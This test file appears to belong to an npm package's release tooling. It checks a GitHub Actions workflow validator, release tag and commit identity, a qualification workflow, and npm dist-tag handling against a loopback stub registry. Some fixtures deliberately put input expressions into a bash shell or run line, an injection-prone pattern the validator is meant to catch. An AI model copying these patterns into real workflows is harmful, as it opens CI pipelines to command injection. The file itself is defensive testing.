			writeFileSync(join(scratch, 'workflow-default.yml'), 'on: push\ndefaults:\n  run:\n    shell: bash -c "${{ inputs.x }}; {0}"\njobs:\n  c:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n');
			writeFileSync(join(scratch, 'release.yml'), pasted);
			found = validateWorkflowDirectory(scratch, ['release.yml']);
		} finally {
			rmSync(scratch, { recursive: true, force: true });
		}
		expect(found.filter((line) => line.startsWith('leak-lane.yml job lane step '))).toHaveLength(1);
		expect(found).toContain('custom.yaml job a step 1 puts an expression in its shell: pass the value through env: and read it as a variable');
		expect(found).toContain('job-default.yml job b puts an expression in its default run shell: pass the value through env: and read it as a variable');
		expect(found).toContain('workflow-default.yml workflow puts an expression in its default run shell: pass the value through env: and read it as a variable');
		// A file a dedicated validator reads is left to it.
		expect(found.some((line) => line.startsWith('release.yml'))).toBe(false);
		expect(found).toHaveLength(4);
	});
});

describe('release source identity', () => {
	it('accepts only the canonical annotated version tag on a clean exact commit', () => {
		expect(validateReleaseContext(context, pkg, git)).toEqual([]);
	});

	it('binds the event revision to the checkout', () => {
		// An event SHA matching neither the tag object nor the checked-out
		// HEAD means the run would publish different bytes than the push.
		expect(validateReleaseContext(
			{ ...context, GITHUB_SHA: 'd'.repeat(40) },
			pkg,
			git
		)).toContain('release event SHA is bound to neither the checked-out HEAD nor the annotated tag object');
		// Either identity is acceptable: the tag object (annotated tag push)
		// or the commit itself.
		expect(validateReleaseContext(
			{ ...context, GITHUB_SHA: 'b'.repeat(40) },
			pkg,
			git
		)).toEqual([]);
	});

	it('runs the release verifier as a real process and gets a diagnosable refusal, not a module crash', async () => {
		// The publication path once died with ERR_MODULE_NOT_FOUND before any
		// check ran, because the workflow invoked this script before npm ci.
		// Spawning it for real proves the module graph loads from a checkout
		// with dependencies installed and that a context mismatch surfaces as
		// the validator's own message.
		const { spawnSync } = await import('node:child_process');
		const result = spawnSync(process.execPath, ['scripts/prepare-release.js'], {
			cwd: fileURLToPath(new URL('..', import.meta.url)),
			encoding: 'utf8',
			windowsHide: true,
			env: { ...process.env, GITHUB_EVENT_NAME: 'pull_request', GITHUB_REF: '', GITHUB_REF_TYPE: '', GITHUB_REF_NAME: '', GITHUB_SHA: '' }
		});
		expect(result.error).toBeUndefined();
		expect(result.status).not.toBe(0);
		const output = (result.stderr || '') + (result.stdout || '');
		expect(output).toContain('release event must be push');
		expect(output).not.toContain('ERR_MODULE_NOT_FOUND');
	}, 30_000);

	it('rejects a branch, retagged package version, lightweight tag, dirty tree, or wrong commit', () => {
		const cases = [
			[{ ...context, GITHUB_REF_TYPE: 'branch' }, git],
			[{ ...context, GITHUB_REF_NAME: pkg.name + '@0.0.0' }, git],
			[context, { ...git, tagType: 'commit' }],
			[context, { ...git, clean: false }],
			[context, { ...git, tagCommit: 'c'.repeat(40) }],
			[context, { ...git, sourceContainsHead: false }],
			[context, { ...git, sourceBranch: 'origin/main' }]
		];
		for (const [env, details] of cases) {
			expect(validateReleaseContext(env, pkg, details).length).toBeGreaterThan(0);
		}
	});
});

describe('install-tuple qualification workflow', () => {
	const qualify = readFileSync(new URL('../.github/workflows/qualify-install-tuple.yml', import.meta.url), 'utf8');
	const refused = (edited, message) => {
		expect(edited).not.toBe(qualify);
		expect(validateQualifyWorkflow(edited).join('\n')).toContain(message);
	};

	it('runs by hand for a published version, without a publication path', () => {
		expect(validateQualifyWorkflow(qualify)).toEqual([]);
		refused(qualify.replace('  workflow_dispatch:\n', '  push:\n    tags: [\'x\']\n  workflow_dispatch:\n'), 'started only by hand');
		refused(qualify.replace('        required: true\n', '        required: false\n'), 'started only by hand');
		refused(qualify.replace('    permissions:\n      contents: read\n', '    permissions:\n      contents: read\n      id-token: write\n'), 'qualify job permissions must be exactly contents read');
		refused(qualify.replace('os: [ubuntu-latest, windows-latest]', 'os: [ubuntu-latest]'), 'Linux and Windows');
		// The version reaches the command through the environment, never as
		// expression text inside the script.
		refused(qualify.replace('--adapter "$VERSION"', '--adapter "${{ inputs.version }}"'), 'qualify job step');
		// The retained folder is the one the script validated, not the raw input.
		refused(qualify.replace('path: ${{ steps.qualify.outputs.reports }}', 'path: docs/qualification/${{ inputs.version }}'), 'qualify job step');
		refused(qualify.replace('        id: qualify' + '\n', ''), 'qualify job step');
		refused(qualify.replace('        run: npm ci\n', '        run: npm ci && npm dist-tag add svelte-adapter-uws@x next\n'), 'must not publish, move a dist-tag');
	});
});

describe('candidate dist-tag on the packed tarball', () => {
	// npm applies the tarball's own publishConfig.tag unless the command names
	// a tag, so the workflow's explicit --tag candidate is what keeps a publish
	// from moving `next`. A stub registry on loopback records the dist-tags of
	// each PUT; nothing reaches a real registry.
	it('publishes under candidate with --tag candidate and under publishConfig.tag without it', async () => {
		const npmCli = process.env.npm_execpath;
		expect(npmCli, 'run under npm so npm_execpath names the CLI').toBeTruthy();
		expect(workflow).toContain('" --tag candidate\n');
		expect(pkg.publishConfig.tag).toBe('next');
		const directory = mkdtempSync(join(tmpdir(), 'uws-publish-tag-'));
		/** @type {Array<Record<string, string>>} */
		const puts = [];
		const server = createServer((req, res) => {
			let body = '';
			req.setEncoding('utf8');
			req.on('data', (chunk) => { body += chunk; });
			req.on('end', () => {
				if (req.method === 'PUT') puts.push(JSON.parse(body)['dist-tags']);
				res.writeHead(req.method === 'PUT' ? 200 : 404, { 'content-type': 'application/json' });
				res.end('{}');
			});
		});
		try {
			// Empty user and global config files, and no proxy for loopback, so no
			// npmrc token or proxy setting reaches or reroutes the stub. Under npm
			// the environment carries npm_config_userconfig/globalconfig, which
			// npm reads before the command line, so they are removed. A global
			// config naming another registry is planted first to prove it.
			const userconfig = join(directory, 'user.npmrc');
			const globalconfig = join(directory, 'global.npmrc');
			const planted = join(directory, 'planted.npmrc');
			writeFileSync(userconfig, '');
			writeFileSync(globalconfig, '');
			writeFileSync(planted, 'registry=http://planted-global.invalid/\n');
			const env = Object.fromEntries(Object.entries({ ...process.env, npm_config_globalconfig: planted })
				.filter(([name]) => !/^npm_config_(?:global|user)config$/i.test(name)));
			const configArgs = ['--userconfig', userconfig, '--globalconfig', globalconfig];
			const config = (key) => spawnSync(process.execPath, [npmCli, 'config', 'get', key, ...configArgs], {
				cwd: directory, encoding: 'utf8', windowsHide: true, env
			}).stdout.trim();
			expect(config('globalconfig')).toBe(globalconfig);
			expect(config('userconfig')).toBe(userconfig);
			expect(config('registry')).not.toContain('planted-global');
			const packed = spawnSync(process.execPath, [npmCli, 'pack', '--json', '--ignore-scripts', '--pack-destination', directory, ...configArgs], {
				cwd: fileURLToPath(new URL('..', import.meta.url)), encoding: 'utf8', windowsHide: true, maxBuffer: 64 * 1024 * 1024, env
			});
			expect(packed.status, packed.stderr).toBe(0);
			const tarball = join(directory, JSON.parse(packed.stdout)[0].filename);
			await new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(undefined)));
			const port = /** @type {import('node:net').AddressInfo} */ (server.address()).port;
			const publish = (extra) => new Promise((resolve, reject) => {
				const child = spawn(process.execPath, [npmCli, 'publish', tarball, ...extra,
					'--registry', `http://127.0.0.1:${port}/`, `--//127.0.0.1:${port}/:_authToken=stub`,
					...configArgs, '--noproxy=127.0.0.1', '--ignore-scripts', '--provenance=false', '--fetch-retries=0'], {
					cwd: directory, windowsHide: true, stdio: ['ignore', 'pipe', 'pipe'], env
				});
				let output = '';
				child.stdout.on('data', (chunk) => { output += chunk; });
				child.stderr.on('data', (chunk) => { output += chunk; });
				child.once('error', reject);
				child.once('close', (status) => resolve({ status, output }));
			});
			const explicit = /** @type {{ status: number, output: string }} */ (await publish(['--tag', 'candidate']));
			expect(explicit.status, explicit.output).toBe(0);
			const implicit = /** @type {{ status: number, output: string }} */ (await publish([]));
			expect(implicit.status, implicit.output).toBe(0);
			expect(puts).toEqual([{ candidate: pkg.version }, { [pkg.publishConfig.tag]: pkg.version }]);
		} finally {
			await new Promise((resolve) => server.close(() => resolve(undefined)));
			if (dirname(directory) !== tmpdir()) throw new Error('Unexpected publish directory');
			rmSync(directory, { recursive: true, force: true });
		}
	}, 120_000);
});
